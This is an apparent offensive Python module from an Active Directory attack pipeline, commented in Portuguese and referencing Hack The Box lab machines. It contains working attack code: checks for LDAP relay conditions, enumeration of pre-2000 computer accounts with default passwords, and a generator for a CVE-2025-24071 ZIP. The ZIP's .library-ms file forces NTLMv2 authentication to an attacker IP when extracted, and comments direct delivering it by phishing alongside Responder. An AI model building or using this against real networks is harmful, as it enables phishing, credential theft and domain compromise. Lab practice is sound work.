"""
Utilitários do pipeline: sincronização de tempo, LDAP signing check,
pre2k computer objects, CVE-2025-24071 (NTLM via ZIP).
"""
import subprocess
import socket
import struct
import re
from pathlib import Path
from rich.console import Console

console = Console()


def _run(cmd: list[str], dry_run: bool = False) -> tuple[int, str, str]:
    console.print(f"[dim]$ {' '.join(cmd)}[/dim]")
    if dry_run:
        return 0, "<dry-run>", ""
    r = subprocess.run(cmd, capture_output=True, text=True)
    if r.stdout:
        console.print(r.stdout, end="")
    if r.returncode != 0 and r.stderr:
        console.print(f"[red]{r.stderr}[/red]", end="")
    return r.returncode, r.stdout, r.stderr


# ─── KERBEROS TIME SYNC ───────────────────────────────────────────────────────

def sync_time(dc_ip: str, dry_run: bool = False) -> bool:
    """
    Sincroniza o clock com o DC antes de operações Kerberos.
    Kerberos rejeita tickets com skew > 5 minutos.
    Ref: darkzero.htb, nanocorp.htb — faketime/ntpdate obrigatório.
    """
    console.print(f"\n[cyan][*] Sincronizando clock com {dc_ip} (Kerberos exige < 5min skew)[/cyan]")

    # Tentar ntpdate primeiro
    rc, stdout, _ = _run(["sudo", "ntpdate", "-u", dc_ip], dry_run)
    if dry_run or rc == 0:
        console.print("[green][+] Clock sincronizado.[/green]")
        return True

    # Fallback: rdate
    rc2, _, _ = _run(["sudo", "rdate", "-n", dc_ip], dry_run)
    if rc2 == 0:
        console.print("[green][+] Clock sincronizado via rdate.[/green]")
        return True

    console.print("[yellow][!] Falha na sincronização automática.[/yellow]")
    console.print(f"[dim]    Manual: sudo ntpdate -u {dc_ip}[/dim]")
    console.print(f"[dim]    Ou usar faketime: faketime \"$(ntpdate -q {dc_ip} | cut -d' ' -f1,2)\" <cmd>[/dim]")
    return False


def get_time_skew(dc_ip: str) -> int:
    """Retorna o skew em segundos entre Kali e o DC (via SMB timestamp)."""
    try:
        import impacket.smbconnection as smbc
        smb = smbc.SMBConnection(dc_ip, dc_ip, timeout=5)
        skew = abs(smb.getServerTimezone())
        console.print(f"[dim]    Clock skew com DC: {skew}s[/dim]")
        return skew
    except Exception:
        return -1


# ─── LDAP SIGNING CHECK ───────────────────────────────────────────────────────

def check_ldap_signing(dc_ip: str, dry_run: bool = False) -> bool:
    """
    Verifica se LDAP signing está DESABILITADO no DC.
    Se desabilitado → relay LDAP é possível (pirate.htb, nanocorp.htb).
    Usa nmap ou crackmapexec ldap-signing module.
    """
    console.print(f"\n[cyan][*] Verificando LDAP signing em {dc_ip}[/cyan]")

    # Via nmap
    cmd = ["nmap", "-p", "389,636", "--script", "ldap-rootdse", dc_ip, "-Pn"]
    rc, stdout, _ = _run(cmd, dry_run)
    if dry_run:
        console.print("[dim][dry-run] resultado: LDAP signing não verificado[/dim]")
        return False

    # Via crackmapexec
    cmd2 = ["crackmapexec", "ldap", dc_ip, "-u", "", "-p", "", "--ldap-signing"]
    rc2, stdout2, _ = _run(cmd2, dry_run)

    signing_required = "signing is required" in (stdout + stdout2).lower()
    if signing_required:
        console.print("[yellow][!] LDAP signing HABILITADO — relay LDAP não funcionará.[/yellow]")
    else:
        console.print("[green][+] LDAP signing DESABILITADO — relay LDAP possível![/green]")
    return not signing_required


def check_ldap_channel_binding(dc_ip: str, dry_run: bool = False) -> bool:
    """
    Verifica LDAP Channel Binding (EPA).
    Se desabilitado junto com signing → relay funciona.
    """
    console.print(f"[dim][*] Verificando LDAP Channel Binding em {dc_ip}...[/dim]")
    cmd = ["crackmapexec", "ldap", dc_ip, "-u", "", "-p", "", "--ldap-channel-binding"]
    rc, stdout, _ = _run(cmd, dry_run)
    enabled = "channel binding is required" in stdout.lower()
    status = "HABILITADO" if enabled else "DESABILITADO"
    color = "yellow" if enabled else "green"
    console.print(f"[{color}]    Channel Binding: {status}[/{color}]")
    return not enabled


# ─── PRE-2000 COMPUTER OBJECTS ────────────────────────────────────────────────

def enum_pre2k(domain: str, dc: str, user: str, password: str | None,
               ntlm_hash: str | None, loot_dir: Path,
               dry_run: bool = False) -> list[str]:
    """
    Enumera computer accounts criados antes do Windows 2000 (senha = hostname em lowercase).
    Ref: pirate.htb writeup — pre2k tool.
    Senha padrão pré-2000: nome_do_computador_lowercase (ex: SERVER01$ → server01)
    """
    console.print(f"\n[cyan][*] Enumerando pre-2000 computer objects[/cyan]")
    console.print("[dim]    Senha padrão: nome do computador em lowercase[/dim]")

    import shutil
    out = loot_dir / "pre2k_results.txt"
    out.parent.mkdir(parents=True, exist_ok=True)

    pre2k_bin = shutil.which("pre2k") or "/opt/pre2k/pre2k"

    cmd = [pre2k_bin, "unauth", "-d", domain, "-dc-ip", dc,
           "-save", "-outputfile", str(out)]
    if password:
        cmd += ["-u", user, "-p", password]
    elif ntlm_hash:
        lm, nt = _split_hash(ntlm_hash)
        cmd += ["-u", user, "-hashes", f"{lm}:{nt}"]

    rc, stdout, _ = _run(cmd, dry_run)
    computers = []
    if not dry_run and out.exists():
        computers = [l.strip() for l in out.read_text().splitlines() if l.strip()]
        if computers:
            console.print(f"[green][+] {len(computers)} pre-2000 computer(s) com senha padrão![/green]")
    return computers


# ─── CVE-2025-24071 (NTLM LEAK VIA ZIP/RAR) ─────────────────────────────────

def generate_ntlm_leak_zip(attacker_ip: str, output_path: Path,
                            dry_run: bool = False) -> Path | None:
    """
    CVE-2025-24071 — cria ZIP malicioso que força autenticação NTLM quando extraído.
    Ref: nanocorp.htb — phishing via hire.nanocorp.htb com ZIP em anexo.
    Combinar com Responder para capturar o hash NTLMv2.
    """
    console.print(f"\n[red][*] CVE-2025-24071 — gerando ZIP para NTLM leak[/red]")
    console.print(f"[yellow]    UNC path: \\\\{attacker_ip}\\share[/yellow]")
    console.print(f"[yellow]    Iniciar Responder ANTES de entregar o ZIP.[/yellow]")

    import shutil
    poc_path = shutil.which("CVE-2025-24071") or "/opt/CVE-2025-24071/poc.py"

    if not Path(poc_path).exists():
        console.print(f"[yellow][!] PoC não encontrado em {poc_path}.[/yellow]")
        console.print(f"[dim]    Instalar: git clone https://github.com/0x6rss/CVE-2025-24071_PoC /opt/CVE-2025-24071[/dim]")
        # Gerar manualmente via Python
        return _generate_ntlm_zip_manual(attacker_ip, output_path, dry_run)

    cmd = ["python3", poc_path, "--ip", attacker_ip, "--out", str(output_path)]
    rc, _, _ = _run(cmd, dry_run)
    if dry_run or output_path.exists():
        console.print(f"[green][+] ZIP malicioso → {output_path}[/green]")
        return output_path
    return None


def _generate_ntlm_zip_manual(attacker_ip: str, output_path: Path,
                                dry_run: bool = False) -> Path | None:
    """
    Gera ZIP com arquivo .library-ms que força UNC auth quando extraído.
    """
    if dry_run:
        console.print(f"[dim][dry-run] ZIP → {output_path}[/dim]")
        return output_path

    library_ms_content = f"""<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <name>@shell32.dll,-34575</name>
  <ownerSID>S-1-5-21-0-0-0-1000</ownerSID>
  <version>6</version>
  <isLibraryPinned>true</isLibraryPinned>
  <iconReference>imageres.dll,-1002</iconReference>
  <templateInfo>
    <folderType>{{fbb3477e-c9e4-4b3b-a2ba-d3f5d3cd46f9}}</folderType>
  </templateInfo>
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <isDefaultSaveLocation>true</isDefaultSaveLocation>
      <isSupported>false</isSupported>
      <simpleLocation>
        <url>\\\\{attacker_ip}\\share</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>"""

    import zipfile
    output_path.parent.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(output_path, "w") as zf:
        zf.writestr("Documents.library-ms", library_ms_content)

    console.print(f"[green][+] ZIP CVE-2025-24071 → {output_path}[/green]")
    console.print(f"[dim]    Entregar via phishing. Quando extraído → NTLMv2 enviado a {attacker_ip}[/dim]")
    return output_path


def _split_hash(h: str) -> tuple[str, str]:
    if ":" in h:
        parts = h.split(":")
        return (parts[0] or "aad3b435b51404eeaad3b435b51404ee"), parts[-1]
    return "aad3b435b51404eeaad3b435b51404ee", h
